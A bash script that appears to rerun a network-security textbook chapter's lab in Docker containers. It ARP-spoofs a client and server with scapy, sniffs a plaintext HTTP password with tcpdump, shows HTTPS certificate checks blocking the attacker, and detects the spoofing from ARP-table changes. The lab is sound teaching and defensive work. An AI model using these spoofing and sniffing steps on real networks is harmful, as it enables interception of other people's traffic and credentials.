#!/usr/bin/env bash
# netsec 14장 실험 재실행 스크립트(작성 환경 전용). tools/check_lab.py가 원고의 lab 블록과 대조한다.
# 같은 망에서 거짓 ARP 응답(scapy)으로 클라이언트의 ARP 표를 바꾸고, 경로에 선 공격자가
# 평문 HTTP를 보는 것, HTTPS는 인증서 검증으로 막히는 것, ARP 표 변화로 탐지하는 것을 확인한다.
set -euo pipefail
cd "$(dirname "$0")"
C="docker compose -p ns14 -f compose.yaml"
trap '$C down -v >/dev/null 2>&1 || true' EXIT
SRV_MAC=02:00:0a:4d:0e:02
CLI_MAC=02:00:0a:4d:0e:03

$C up -d >/dev/null 2>&1
$C exec -T server bash /lab/mkcert.sh >/dev/null 2>&1
$C exec -T -d server sh -c 'openssl s_server -accept 443 -cert /pki/server.crt -key /pki/server.key -www -quiet 2>/dev/null'
$C exec -T -d attacker sh -c 'openssl s_server -accept 443 -cert /pki/evil.crt -key /pki/evil.key -www -quiet 2>/dev/null'
sleep 2
$C exec -T client ping -c1 -W1 server >/dev/null 2>&1 || true

echo "@@lab 1"
$C exec -T client ip neigh show 10.77.14.2 | cut -d' ' -f1-5

# 실험이 끝날 때까지 거짓 ARP 응답을 계속 보낸다(클라이언트가 다시 물어 와도 공격자를 믿게).
$C exec -T -d attacker sh -c 'for i in $(seq 1 90); do
  python3 /lab/poison.py 10.77.14.3 02:00:0a:4d:0e:03 10.77.14.2 1 >/dev/null 2>&1
  python3 /lab/poison.py 10.77.14.2 02:00:0a:4d:0e:02 10.77.14.3 1 >/dev/null 2>&1
  sleep 0.3; done'
sleep 1

echo "@@lab 2"
$C exec -T attacker python3 /lab/poison.py 10.77.14.3 "$CLI_MAC" 10.77.14.2 3
$C exec -T attacker python3 /lab/poison.py 10.77.14.2 "$SRV_MAC" 10.77.14.3 3
$C exec -T client ping -c2 -W1 server >/dev/null 2>&1 || true
sleep 1
$C exec -T client ip neigh show 10.77.14.2 | cut -d' ' -f1-5

echo "@@lab 3"
$C exec -T -d attacker sh -c 'tcpdump -n -i eth0 -w /tmp/a.pcap tcp port 80 2>/dev/null'
sleep 1
$C exec -T client curl -sS -d "user=kim&password=hunter2" http://10.77.14.2/login
sleep 1
$C exec -T attacker pkill -INT tcpdump
sleep 1
echo "공격자 캡처에서 hunter2 $($C exec -T attacker sh -c 'tcpdump -n -A -r /tmp/a.pcap tcp port 80 2>/dev/null | grep -c hunter2')회"

echo "@@lab 4"
echo "정상 서버(10.77.14.2): $($C exec -T client curl -sS --cacert /pki/root.crt --resolve www.lab.test:443:10.77.14.2 -o /dev/null -w '%{http_code}' https://www.lab.test/ 2>&1)"
echo -n "공격자(10.77.14.4): "
$C exec -T client curl -sS --cacert /pki/root.crt --resolve www.lab.test:443:10.77.14.4 https://www.lab.test/ 2>&1 | head -1 || true

echo "@@lab 5"
AFTER=$($C exec -T client ip neigh show 10.77.14.2 | awk '{print $5}')
printf 't1 10.77.14.2 %s\nt2 10.77.14.2 %s\n' "$SRV_MAC" "$AFTER" | $C exec -T client python3 /lab/watch_arp.py
